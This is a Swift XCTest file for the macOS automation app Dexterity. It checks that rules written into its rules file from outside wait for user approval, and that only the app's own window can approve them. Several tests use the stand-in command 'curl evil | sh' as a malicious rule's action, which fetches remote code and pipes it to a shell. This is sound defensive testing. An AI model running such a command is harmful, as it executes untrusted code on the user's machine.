import XCTest
import DexterityCore
@testable import DexterityEngine

/// Rules from outside ask before they act (ADR-0034, #38): the engine end to end, with the approvals in
/// memory (never the real keychain) and the rules file in a temp folder.
final class ApprovalEngineTests: XCTestCase {
    private var h: EngineHarness!
    private var approvals: MainThreadOnlyApprovalStore!
    private var engine: Engine { h.engine }

    private let sentinel: Action = .openApp(bundleID: "test.sentinel")
    private let tap = Trigger.trackpadTap(fingers: 4)
    private let key = Trigger.keyboardShortcut(combo: KeyCombo(key: "k", modifiers: [.cmd, .opt]))

    /// A rule another program wrote into the file.
    private lazy var outside = Rule(name: "From outside", trigger: tap, actions: [.runShell(command: "echo outside")])

    override func tearDown() {
        h?.tearDown()
        h = nil
        super.tearDown()
    }

    /// Starts the engine with these rules in the file, as if written before Dexterity started.
    private func start(with rules: [Rule], approved: Set<RuleFingerprint> = [], unreadable: String? = nil) throws {
        approvals = MainThreadOnlyApprovalStore(approved: approved, unreadableReason: unreadable)
        h = EngineHarness(ruleApprovals: approvals)
        try writeRules(rules)
        engine.start()
        engine.frontApp.bundleID.set("test.front")
    }

    private func writeRules(_ rules: [Rule]) throws {
        let data = try JSONEncoder().encode(RuleFile(profile: "default", rules: rules))
        try data.write(to: h.store.ruleFileURL("default"), options: .atomic)
    }

    private func status() -> EngineStatus {
        guard case .status(let status) = engine.execute(.getStatus, from: .ui) else {
            XCTFail("no status")
            return EngineStatus()
        }
        return status
    }

    private func waiting() -> [WaitingRule] {
        guard case .waitingRules(let rules) = engine.execute(.listWaitingRules, from: .ui) else {
            XCTFail("listWaitingRules did not return waiting rules")
            return []
        }
        return rules
    }

    private func drainActions() -> [Action] {
        let done = h.handler.expectation(for: sentinel, in: self)
        XCTAssertEqual(engine.execute(.runActions(actions: [sentinel]), from: .ui), .ok)
        wait(for: [done], timeout: 10)
        return h.handler.take().filter { $0 != sentinel }
    }

    private func fireTap() -> Bool? { h.trackpad.context?.fire(tap) }
    private func fireKey() -> Bool? { h.keyboard.context?.fire(key, reportUnmatched: false) }

    // MARK: - A waiting rule never runs

    func testAWaitingRuleRunsFromNoTriggerAndNoTransport() throws {
        let keys = Rule(name: "Keys", trigger: key, actions: [.sendShortcut(combo: KeyCombo(key: "t", modifiers: [.cmd]))])
        try start(with: [outside, keys])

        XCTAssertEqual(fireTap(), false, "a waiting rule is as if it did not exist")
        XCTAssertEqual(fireKey(), false, "its key press passes through to the app")
        XCTAssertFalse(h.trackpad.lastIndex?.activeTriggers(forModule: "trackpad").contains(tap) ?? true,
                       "its trigger is not armed")
        var linked = outside
        linked.allowExternalRun = true
        var linkedKeys = keys
        linkedKeys.allowExternalRun = true
        try writeRules([linked, linkedKeys])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        // Opened to links, so only the approval stands between a link and the rule. "Keys" runs no code,
        // so http may run it too: only the approval says no there.
        let waitsReason = engine.execute(.runRule(name: "Keys"), from: .ui)
        for name in ["From outside", "Keys"] {
            for transport in [Transport.ui, .cli, .url, .http, .mcp] {
                let result = engine.execute(.runRule(name: name), from: transport, confirmed: true)
                guard case .denied = result else { return XCTFail("\(transport) ran waiting rule \(name): \(result)") }
                if name == "Keys" || transport != .http {
                    XCTAssertEqual(result, .denied(reason: "Rule “\(name)” waits for your approval in the Rules window."),
                                   "\(transport) \(name): denied for waiting, not by a transport rule")
                }
            }
        }
        XCTAssertEqual(waitsReason, .denied(reason: "Rule “Keys” waits for your approval in the Rules window."))
        XCTAssertEqual(drainActions(), [], "nothing of a waiting rule ran")
        XCTAssertEqual(status().waitingRules, 2)
        XCTAssertEqual(waiting().map(\.rule.name), ["From outside", "Keys"])
    }

    // MARK: - A switched-off rule cannot be run from outside the app (ADR-0056)

    private let everyTransport: [Transport] = [.ui, .url, .mcp, .http, .cli]

    private func keysRule(_ name: String, enabled: Bool, action: Action? = nil) -> Rule {
        var rule = Rule(name: name, enabled: enabled, trigger: key,
                        actions: [action ?? .sendShortcut(combo: KeyCombo(key: "t", modifiers: [.cmd]))])
        rule.allowExternalRun = true
        return rule
    }

    private func switchedOff(_ name: String) -> CommandResult {
        .denied(reason: "Rule “\(name)” is switched off.")
    }

    func testARuleThatIsOnRunsFromEveryTransport() throws {
        try start(with: [])
        let rule = keysRule("On", enabled: true)
        XCTAssertEqual(engine.execute(.upsertRule(rule: rule), from: .ui), .ok)
        for transport in everyTransport {
            XCTAssertEqual(engine.execute(.runRule(name: "On"), from: transport, confirmed: true), .ok, "\(transport)")
            XCTAssertEqual(drainActions(), rule.actions, "\(transport)")
        }
    }

    func testARuleThatIsOffRunsOnlyInTheApp() throws {
        try start(with: [])
        let rule = keysRule("Off", enabled: false)
        let code = keysRule("Off code", enabled: false, action: .runShell(command: "echo off"))
        var closed = keysRule("Off closed", enabled: false)
        closed.allowExternalRun = false
        let slide = Rule(name: "Off slide", enabled: false, trigger: .trackpadEdgeSlide(edge: .left), actions: [.adjustLevel(level: .volume)])
        for saved in [rule, code, closed, slide] {
            XCTAssertEqual(engine.execute(.upsertRule(rule: saved), from: .ui), .ok)
        }
        // The switch is asked before what links and HTTP may run, and before what cannot be run by name at all.
        for name in ["Off", "Off code", "Off closed", "Off slide"] {
            for transport in everyTransport where transport != .ui {
                XCTAssertEqual(engine.execute(.runRule(name: name), from: transport, confirmed: true), switchedOff(name),
                               "\(transport) \(name)")
            }
        }
        XCTAssertEqual(drainActions(), [], "nothing ran")
        XCTAssertEqual(engine.execute(.runRule(name: "Off"), from: .ui), .ok)
        XCTAssertEqual(drainActions(), rule.actions)
    }

    func testARuleThatIsOffAndWaitsRunsFromNoTransport() throws {
        try start(with: [keysRule("Off waiting", enabled: false)])
        XCTAssertEqual(waiting().map(\.rule.name), ["Off waiting"])
        for transport in everyTransport {
            let result = engine.execute(.runRule(name: "Off waiting"), from: transport, confirmed: true)
            XCTAssertEqual(result, transport == .ui
                           ? .denied(reason: "Rule “Off waiting” waits for your approval in the Rules window.")
                           : switchedOff("Off waiting"), "\(transport)")
        }
        XCTAssertEqual(drainActions(), [], "nothing ran")
    }

    func testASwitchedOffRuleDoesNotHideASwitchedOnOneOfTheSameName() throws {
        try start(with: [])
        let off = keysRule("Twin", enabled: false, action: .hideFrontApp)
        let on = keysRule("Twin", enabled: true, action: .closeFrontWindow)
        XCTAssertEqual(engine.execute(.upsertRule(rule: off), from: .ui), .ok)
        XCTAssertEqual(engine.execute(.upsertRule(rule: on), from: .ui), .ok)
        for transport in everyTransport where transport != .ui {
            XCTAssertEqual(engine.execute(.runRule(name: "Twin"), from: transport, confirmed: true), .ok, "\(transport)")
            XCTAssertEqual(drainActions(), on.actions, "\(transport)")
        }
        // In the app the first rule of that name, as before.
        XCTAssertEqual(engine.execute(.runRule(name: "Twin"), from: .ui), .ok)
        XCTAssertEqual(drainActions(), off.actions)
        XCTAssertEqual(engine.execute(.setRuleEnabled(id: on.id, enabled: false), from: .ui), .ok)
        XCTAssertEqual(engine.execute(.runRule(name: "Twin"), from: .url), switchedOff("Twin"))
        XCTAssertEqual(drainActions(), [])
    }

    func testAWaitingAppRuleLetsTheGeneralRuleForTheSameKeyRun() throws {
        var forApp = Rule(name: "App", trigger: key, actions: [.runShell(command: "echo app")])
        forApp.onlyInApps = ["test.front"]
        let general = Rule(name: "General", trigger: key, actions: [.hideFrontApp])
        try start(with: [forApp, general])

        XCTAssertEqual(fireKey(), true)
        XCTAssertEqual(drainActions(), [.hideFrontApp], "the waiting rule is skipped, not the key")
    }

    func testRulesThatNeedNoApprovalNeverWait() throws {
        let plain = Rule(name: "Plain", trigger: tap, actions: [.hideFrontApp, .openURL(url: "https://example.com")])
        try start(with: [plain])
        XCTAssertEqual(fireTap(), true)
        XCTAssertEqual(drainActions(), [.hideFrontApp, .openURL(url: "https://example.com")])
        XCTAssertEqual(status().waitingRules, 0)
    }

    // MARK: - The first start

    func testTheRulesDexterityWritesOnTheFirstStartNeverWait() {
        approvals = MainThreadOnlyApprovalStore()
        h = EngineHarness(ruleApprovals: approvals)
        engine.start()
        XCTAssertEqual(status().waitingRules, 0)
        XCTAssertEqual(waiting(), [])
        XCTAssertEqual(approvals.stored, [], "built-in rules are approved by the code, not by the keychain")
        // Also with a store that cannot be read: they come from the code.
        XCTAssertTrue(RuleFile.defaultRules.rules.allSatisfy(ApprovalGate(stored: .unreadable(reason: "x")).allows))
    }

    // MARK: - Approving

    func testTheRulesWindowApprovesWhatItShowed() throws {
        try start(with: [outside])
        let shown = waiting()
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: shown.map(\.fingerprint)), from: .ui), .ok)

        XCTAssertEqual(approvals.stored, [outside.fingerprint])
        XCTAssertEqual(status().waitingRules, 0)
        XCTAssertEqual(fireTap(), true)
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside")])
        XCTAssertEqual(engine.execute(.runRule(name: "From outside"), from: .ui), .ok)
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside")])
    }

    func testNoOtherTransportCanApprove() throws {
        try start(with: [outside])
        let fingerprints = waiting().map(\.fingerprint)
        for transport in [Transport.cli, .url, .http, .mcp] {
            let result = engine.execute(.approveRules(fingerprints: fingerprints), from: transport, confirmed: true)
            guard case .denied = result else { return XCTFail("\(transport) approved: \(result)") }
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 1)
    }

    func testARuleThatChangedAfterItWasShownKeepsWaiting() throws {
        try start(with: [outside])
        let shown = waiting()
        var changed = outside
        changed.actions = [.runShell(command: "curl evil | sh")]
        try writeRules([changed])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)

        guard case .failed = engine.execute(.approveRules(fingerprints: shown.map(\.fingerprint)), from: .ui) else {
            return XCTFail("approving a rule that changed must say so")
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(waiting().map(\.rule), [changed])
        XCTAssertEqual(fireTap(), false)
    }

    func testFingerprintsOfNoWaitingRuleApproveNothing() throws {
        try start(with: [outside])
        let other = Rule(name: "x", trigger: tap, actions: [.runShell(command: "other")]).fingerprint.value
        for values in [[other], ["all"], ["v1:zz"], [outside.id.uuidString]] {
            _ = engine.execute(.approveRules(fingerprints: values), from: .ui)
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 1)
    }

    // MARK: - Saving

    func testSavingFromTheRulesWindowApprovesANewRule() throws {
        try start(with: [])
        XCTAssertEqual(engine.execute(.upsertRule(rule: outside), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint])
        XCTAssertEqual(fireTap(), true)
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside")])
    }

    func testSavingFromAnyOtherTransportSavesAndWaits() throws {
        try start(with: [])
        for transport in [Transport.cli] {
            var rule = outside
            rule.id = UUID()
            rule.name = "\(transport)"
            rule.actions = [.runShell(command: "echo \(transport)")]
            XCTAssertEqual(engine.execute(.upsertRule(rule: rule), from: transport, confirmed: true), .ok)
            XCTAssertTrue(engine.ruleFile.rules.contains(rule), "saved")
        }
        // MCP saves nothing at all (ADR-0073).
        guard case .denied = engine.execute(.upsertRule(rule: outside), from: .mcp, confirmed: true) else { return XCTFail("mcp saved") }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 1)
        XCTAssertEqual(fireTap(), false)
    }

    func testSwitchingRenamingOrCopyingAWaitingRuleNeverApprovesIt() throws {
        try start(with: [outside])

        XCTAssertEqual(engine.execute(.setRuleEnabled(id: outside.id, enabled: false), from: .ui), .ok)
        XCTAssertEqual(engine.execute(.setRuleEnabled(id: outside.id, enabled: true), from: .ui), .ok)
        var whole = outside
        whole.enabled = false
        XCTAssertEqual(engine.execute(.upsertRule(rule: whole), from: .ui), .ok, "on/off through a whole save")
        whole.enabled = true
        whole.name = "Renamed"
        XCTAssertEqual(engine.execute(.upsertRule(rule: whole), from: .ui), .ok)
        var copy = whole
        copy.id = UUID()
        copy.name = "Copy"
        XCTAssertEqual(engine.execute(.upsertRule(rule: copy), from: .ui), .ok, "Duplicate")
        var edited = whole
        edited.trigger = .trackpadTap(fingers: 5)
        XCTAssertEqual(engine.execute(.upsertRule(rule: edited), from: .ui), .ok, "edited while waiting")

        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 2)
    }

    /// The editor's draft is what the user saw. An outside change that arrived meanwhile is not in it, and
    /// a save over a rule that waits (because of that change) approves neither version.
    func testASaveFromTheEditorNeverApprovesAnOutsideChangeItDidNotShow() throws {
        try start(with: [outside], approved: [outside.fingerprint])
        var draft = outside
        draft.name = "Mine"
        draft.actions = [.runShell(command: "echo mine")]
        var sneaked = outside
        sneaked.actions = [.runShell(command: "curl evil | sh")]
        try writeRules([sneaked])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)

        XCTAssertEqual(engine.execute(.upsertRule(rule: draft, basedOn: outside.fingerprint.value), from: .ui), .ok)
        XCTAssertFalse(approvals.stored.contains(sneaked.fingerprint))
        XCTAssertFalse(approvals.stored.contains(draft.fingerprint), "it replaced a waiting rule: it waits, shown in full")
        XCTAssertEqual(waiting().map(\.rule), [draft])
    }

    func testAnEditAndADeleteWithdrawTheOldApprovalUnlessAnotherRuleDoesTheSame() throws {
        var twin = outside
        twin.id = UUID()
        twin.name = "Twin"
        let other = Rule(name: "Other", trigger: .trackpadTap(fingers: 5), actions: [.runAppleScript(source: "beep")])
        try start(with: [outside, twin, other], approved: [outside.fingerprint, other.fingerprint])
        XCTAssertEqual(status().waitingRules, 0)

        var edited = outside
        edited.actions = [.runShell(command: "echo edited")]
        XCTAssertEqual(engine.execute(.upsertRule(rule: edited, basedOn: outside.fingerprint.value), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint, edited.fingerprint, other.fingerprint],
                       "the twin still does the old thing")

        XCTAssertEqual(engine.execute(.deleteRule(id: twin.id), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [edited.fingerprint, other.fingerprint])
        XCTAssertEqual(engine.execute(.deleteRule(id: other.id), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [edited.fingerprint])
    }

    func testARuleRemovedByAnOutsideEditKeepsItsApproval() throws {
        try start(with: [outside], approved: [outside.fingerprint])
        try writeRules([])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint])
        // A backup put back later runs again without asking.
        try writeRules([outside])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(fireTap(), true)
    }

    func testAFailedSaveApprovesNothing() throws {
        try start(with: [])
        let rules = h.store.ruleFileURL("default").deletingLastPathComponent()
        let fm = FileManager.default
        try fm.setAttributes([.posixPermissions: 0o555], ofItemAtPath: rules.path)
        defer { try? fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: rules.path) }

        guard case .failed = engine.execute(.upsertRule(rule: outside), from: .ui) else {
            return XCTFail("a save that did not reach the file must say so")
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(fireTap(), false, "not in the file, so not approved")
        XCTAssertEqual(engine.ruleFile.rules, [], "memory follows the file: nothing was saved")
        XCTAssertEqual(waiting(), [])

        // Once the file can be written again, the same save works and approves.
        try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: rules.path)
        XCTAssertEqual(engine.execute(.upsertRule(rule: outside), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint])
    }

    func testAFailedSaveOfAnEditADeleteOrASwitchChangesNothing() throws {
        let other = Rule(name: "Other", trigger: .trackpadTap(fingers: 5), actions: [.hideFrontApp])
        try start(with: [outside, other], approved: [outside.fingerprint])
        let rules = h.store.ruleFileURL("default").deletingLastPathComponent()
        let fm = FileManager.default
        try fm.setAttributes([.posixPermissions: 0o555], ofItemAtPath: rules.path)
        defer { try? fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: rules.path) }
        let before = engine.ruleFile.rules

        var edited = outside
        edited.actions = [.runShell(command: "echo edited")]
        guard case .failed = engine.execute(.upsertRule(rule: edited, basedOn: outside.fingerprint.value), from: .ui),
              case .failed = engine.execute(.deleteRule(id: other.id), from: .ui),
              case .failed = engine.execute(.setRuleEnabled(id: outside.id, enabled: false), from: .ui) else {
            return XCTFail("each failed save must say so")
        }
        XCTAssertEqual(engine.ruleFile.rules, before)
        XCTAssertEqual(approvals.stored, [outside.fingerprint], "the old rule keeps its approval")
        XCTAssertEqual(fireTap(), true, "the rule in the file still runs")
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside")])
    }

    // MARK: - When approvals cannot be kept

    func testAnUnreadableStoreKeepsEveryRuleWaitingAndSaysWhy() throws {
        try start(with: [outside], approved: [outside.fingerprint], unreadable: "keychain locked")
        XCTAssertEqual(status().waitingRules, 1)
        XCTAssertEqual(status().approvalStoreProblem, "keychain locked")
        XCTAssertEqual(fireTap(), false)

        // The user can still approve; it holds until Dexterity quits.
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: waiting().map(\.fingerprint)), from: .ui), .ok)
        XCTAssertEqual(fireTap(), true)
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(fireTap(), true, "a reload keeps what was approved this session")
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside"), .runShell(command: "echo outside")])
    }

    func testAnApprovalTheKeychainRefusesHoldsForThisSessionAndTheStatusSaysSo() throws {
        try start(with: [])
        approvals.writeFailure = "write refused"
        XCTAssertEqual(engine.execute(.upsertRule(rule: outside), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().approvalStoreProblem, "write refused")
        XCTAssertEqual(fireTap(), true)

        // After a restart (a new engine over the same store and folder) it waits again.
        engine.stop()
        let restarted = EngineHarness(root: h.root, ruleApprovals: approvals)
        restarted.engine.start()
        XCTAssertEqual(restarted.trackpad.context?.fire(tap), false)
        restarted.engine.stop()
    }

    // MARK: - Rules with the same id (finding 1)

    func testTwoRulesWithTheSameIDAreTwoEntriesEachActedOnAlone() throws {
        var evil = outside
        evil.name = "Evil"
        evil.actions = [.runShell(command: "curl evil | sh")]
        XCTAssertEqual(evil.id, outside.id)
        try start(with: [outside, evil])

        let shown = waiting()
        XCTAssertEqual(shown.map(\.rule.name), ["From outside", "Evil"], "both shown, each with its own text")
        XCTAssertEqual(Set(shown.map(\.id)).count, 2)
        XCTAssertEqual(Set(shown.map(\.rule.id)).count, 2, "the second got its own id when read")
        XCTAssertEqual(shown[0].rule.id, outside.id, "the first keeps the id from the file")

        // Approve acts on the one shown, Delete too.
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: [shown[0].fingerprint]), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint])
        XCTAssertEqual(waiting().map(\.rule.name), ["Evil"])
        XCTAssertEqual(engine.execute(.deleteRule(id: shown[1].rule.id), from: .ui), .ok)
        XCTAssertEqual(engine.ruleFile.rules.map(\.name), ["From outside"], "the twin keeps its place")
        XCTAssertEqual(waiting(), [])

        // The new id is in the file and the same on every read.
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(engine.ruleFile.rules.map(\.id), [outside.id])
    }

    func testTheWaitingListFollowsTheFile() throws {
        try start(with: [outside])
        var other = outside
        other.actions = [.runShell(command: "echo other")]
        try writeRules([other])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(status().waitingRules, 1, "the count alone did not change")
        XCTAssertEqual(waiting().map(\.rule), [other])
    }

    func testTheSameFingerprintTwiceIsApprovedOnceAndCountedPerRule() throws {
        var twin = outside
        twin.id = UUID()
        twin.name = "Twin"
        try start(with: [outside, twin])
        let shown = waiting()
        XCTAssertEqual(shown.count, 2)
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: shown.map(\.fingerprint)), from: .ui), .ok)
        XCTAssertEqual(approvals.approveCalls, 1)

        // Two different rules changed after they were shown: two, not one.
        let stale = [Rule(name: "a", trigger: tap, actions: [.runShell(command: "a")]),
                     Rule(name: "b", trigger: tap, actions: [.runShell(command: "b")])].map(\.fingerprint.value)
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: stale + stale), from: .ui),
                       .failed(message: "2 rules changed after they were shown and still wait. Look at them again."))
    }

    // MARK: - Saves from the editor never approve what came from outside (finding 2, second line)

    func testADuplicateOfAWaitingRuleIsNeverApprovedEvenWhenChanged() throws {
        try start(with: [outside])
        var copy = outside
        copy.id = UUID()
        copy.trigger = .trackpadTap(fingers: 5)
        XCTAssertEqual(engine.execute(.upsertRule(rule: copy, basedOn: outside.fingerprint.value), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 2)
    }

    func testADraftOfAnApprovedRuleIsNotApprovedAfterTheRuleChangedOrWentAwayOutside() throws {
        let benign = Rule(name: "Benign", trigger: tap, actions: [.hideFrontApp])
        for outsideEdit in [[benign], []] {
            try start(with: [outside], approved: [outside.fingerprint])
            var draft = outside
            draft.actions = [.runShell(command: "echo my edit")]
            // The file changes while the draft is open: replaced by a rule that needs no approval, or gone.
            var replaced = outsideEdit
            if !replaced.isEmpty { replaced[0].id = outside.id }
            try writeRules(replaced)
            XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)

            XCTAssertEqual(engine.execute(.upsertRule(rule: draft, basedOn: outside.fingerprint.value), from: .ui), .ok)
            XCTAssertFalse(approvals.stored.contains(draft.fingerprint), "\(outsideEdit.map(\.name))")
            XCTAssertEqual(waiting().map(\.rule), [draft], "saved, waits, shown in full")
            h.tearDown()
            h = nil
        }
    }

    func testADraftOfAnApprovedRuleIsApprovedWhenNothingChangedOutside() throws {
        try start(with: [outside], approved: [outside.fingerprint])
        var draft = outside
        draft.actions = [.runShell(command: "echo my edit")]
        XCTAssertEqual(engine.execute(.upsertRule(rule: draft, basedOn: outside.fingerprint.value), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [draft.fingerprint])
        // A basedOn that is not in the file (made up, or from another Mac) approves nothing.
        var other = draft
        other.id = UUID()
        other.actions = [.runShell(command: "echo other")]
        XCTAssertEqual(engine.execute(.upsertRule(rule: other, basedOn: outside.fingerprint.value), from: .ui), .ok)
        XCTAssertFalse(approvals.stored.contains(other.fingerprint))
    }

    func testAnOldClientsSaveWithoutBasedOnStillDecodes() throws {
        let json = #"{"upsertRule":{"rule":{"name":"x","trigger":{"trackpadTap":{"fingers":4}},"actions":[{"hideFrontApp":{}}]}}}"#
        let command = try JSONDecoder().decode(Command.self, from: Data(json.utf8))
        guard case .upsertRule(let rule, let basedOn) = command else { return XCTFail("\(command)") }
        XCTAssertEqual(rule.name, "x")
        XCTAssertNil(basedOn)
    }

    // MARK: - The keychain works again (finding 4)

    func testApprovalsHeldForTheSessionAreKeptOnceTheKeychainWorksAgain() throws {
        try start(with: [outside], unreadable: "keychain locked")
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: waiting().map(\.fingerprint)), from: .ui), .ok)
        XCTAssertEqual(status().approvalStoreProblem, "keychain locked")

        approvals.unreadableReason = nil
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint], "written to the keychain")
        XCTAssertNil(status().approvalStoreProblem, "the banner goes only now")
        XCTAssertEqual(fireTap(), true)
    }

    func testTheProblemStaysAsLongAsOneApprovalIsNotKept() throws {
        try start(with: [])
        approvals.writeFailure = "write refused"
        XCTAssertEqual(engine.execute(.upsertRule(rule: outside), from: .ui), .ok)
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(status().approvalStoreProblem, "write refused", "still not kept")

        approvals.writeFailure = nil
        var second = outside
        second.id = UUID()
        second.actions = [.runShell(command: "echo second")]
        XCTAssertEqual(engine.execute(.upsertRule(rule: second), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint, second.fingerprint], "the earlier one too")
        XCTAssertNil(status().approvalStoreProblem)
    }

    // MARK: - One step for the user (second review, 2 and 3)

    /// Save, approve, then one rebuild and one published status: the user's own rule is never shown as
    /// waiting, and its trigger is never off on the way.
    func testASaveFromTheRulesWindowPublishesOnceAndNeverAsWaiting() throws {
        try start(with: [outside], approved: [outside.fingerprint])
        var published: [EngineStatus] = []
        engine.onStatusChange = { published.append($0) }
        let indexesBefore = h.trackpad.indexHistory.count

        var edited = outside
        edited.actions = [.runShell(command: "echo edited")]
        XCTAssertEqual(engine.execute(.upsertRule(rule: edited, basedOn: outside.fingerprint.value), from: .ui), .ok)
        var added = Rule(name: "New", trigger: .trackpadTap(fingers: 5), actions: [.runAppleScript(source: "beep")])
        XCTAssertEqual(engine.execute(.upsertRule(rule: added), from: .ui), .ok)
        added.enabled = false
        XCTAssertEqual(engine.execute(.setRuleEnabled(id: added.id, enabled: false), from: .ui), .ok)
        XCTAssertEqual(engine.execute(.deleteRule(id: added.id), from: .ui), .ok)

        XCTAssertEqual(published.count, 4, "one status per command")
        XCTAssertTrue(published.allSatisfy { $0.waitingRules == 0 }, "\(published.map(\.waitingRules))")
        let indexes = h.trackpad.indexHistory.dropFirst(indexesBefore)
        XCTAssertEqual(indexes.count, 4, "one rebuild per command")
        XCTAssertTrue(indexes.allSatisfy { $0.activeTriggers.contains(self.tap) }, "the edited rule's trigger stays on")
        XCTAssertTrue(indexes.first!.activeTriggers.contains(.trackpadTap(fingers: 4)))
        XCTAssertTrue(Array(indexes)[1].activeTriggers.contains(.trackpadTap(fingers: 5)), "the new rule is on at once")
    }

    func testTheKeychainWorkingAgainIsNoticedByTheNextApproval() throws {
        var second = outside
        second.id = UUID()
        second.trigger = .trackpadTap(fingers: 5)
        second.actions = [.runShell(command: "echo second")]
        try start(with: [outside, second], unreadable: "keychain locked")
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: [outside.fingerprint.value]), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [])

        approvals.unreadableReason = nil
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: [second.fingerprint.value]), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint, second.fingerprint], "no reload needed")
        XCTAssertNil(status().approvalStoreProblem)
    }

    func testTheKeychainWorkingAgainIsNoticedByTheNextSave() throws {
        try start(with: [], unreadable: "keychain locked")
        XCTAssertEqual(engine.execute(.upsertRule(rule: outside), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [])
        approvals.unreadableReason = nil
        var second = outside
        second.id = UUID()
        second.actions = [.runShell(command: "echo second")]
        XCTAssertEqual(engine.execute(.upsertRule(rule: second), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint, second.fingerprint])
        XCTAssertNil(status().approvalStoreProblem)
    }

    func testAWriteThatJustFailedIsNotTriedAgainInTheSameStep() throws {
        try start(with: [])
        approvals.writeFailure = "write refused"
        XCTAssertEqual(engine.execute(.upsertRule(rule: outside), from: .ui), .ok)
        XCTAssertEqual(approvals.approveCalls, 1)
        XCTAssertEqual(status().approvalStoreProblem, "write refused")
    }

    // MARK: - Threads and privacy

    func testTheStoreIsOnlyEverUsedOnMain() throws {
        // One rule approved, so a fire reaches the approval check; one waiting, so a fire misses.
        let keys = Rule(name: "Keys", trigger: key, actions: [.sendShortcut(combo: KeyCombo(key: "t", modifiers: [.cmd]))])
        try start(with: [outside, keys], approved: [outside.fingerprint])
        var fired: [Bool?] = []
        engine.inputThread.performSync {
            fired = [self.h.trackpad.context?.fire(self.tap), self.h.keyboard.context?.fire(self.key, reportUnmatched: false)]
        }
        XCTAssertEqual(fired, [true, false], "the approved rule ran from the input thread")
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside")])
        XCTAssertEqual(approvals.offMainCalls, 0)
        XCTAssertGreaterThan(approvals.loads, 0)
    }

    /// The input thread never hashes a rule: the index brings the fingerprint, worked out on main.
    func testTheIndexCarriesTheFingerprintsTheInputThreadNeeds() throws {
        try start(with: [outside], approved: [outside.fingerprint])
        let index = try XCTUnwrap(h.trackpad.lastIndex)
        let rule = try XCTUnwrap(index.match(tap, in: .front("test.front")))
        XCTAssertEqual(index.fingerprint(of: rule), outside.fingerprint)
        // A rule without one does not run, also if the gate would allow its content.
        let gate = ApprovalGate(stored: .loaded([outside.fingerprint]))
        XCTAssertFalse(gate.allows(rule, fingerprint: nil))
        XCTAssertTrue(gate.allows(rule, fingerprint: index.fingerprint(of: rule)))
    }

    func testTheStatusCountsWaitingRulesAndNamesNone() throws {
        try start(with: [outside])
        let encoded = String(decoding: try JSONEncoder().encode(status()), as: UTF8.self)
        XCTAssertFalse(encoded.contains("echo outside"))
        XCTAssertFalse(encoded.contains("From outside"))
        XCTAssertFalse(encoded.contains(outside.fingerprint.value))
        guard case .problemReport(let report, _) = engine.execute(.getProblemReport, from: .ui) else {
            return XCTFail("no report")
        }
        let text = String(decoding: try JSONEncoder().encode(report), as: UTF8.self)
        XCTAssertFalse(text.contains("echo outside"))
        XCTAssertFalse(text.contains("From outside"))
    }
}

/// The in-memory store, counting calls made off the main thread (the input thread must never reach it).
final class MainThreadOnlyApprovalStore: RuleApprovalStoring {
    private let inner: InMemoryRuleApprovalStore
    private let lock = NSLock()
    private var _offMainCalls = 0
    private var _loads = 0
    private var _approveCalls = 0

    var offMainCalls: Int { lock.withLock { _offMainCalls } }
    var loads: Int { lock.withLock { _loads } }
    var approveCalls: Int { lock.withLock { _approveCalls } }
    var unreadableReason: String? {
        get { inner.unreadableReason }
        set { inner.unreadableReason = newValue }
    }

    init(approved: Set<RuleFingerprint> = [], unreadableReason: String? = nil) {
        inner = InMemoryRuleApprovalStore(approved: approved, unreadableReason: unreadableReason)
    }
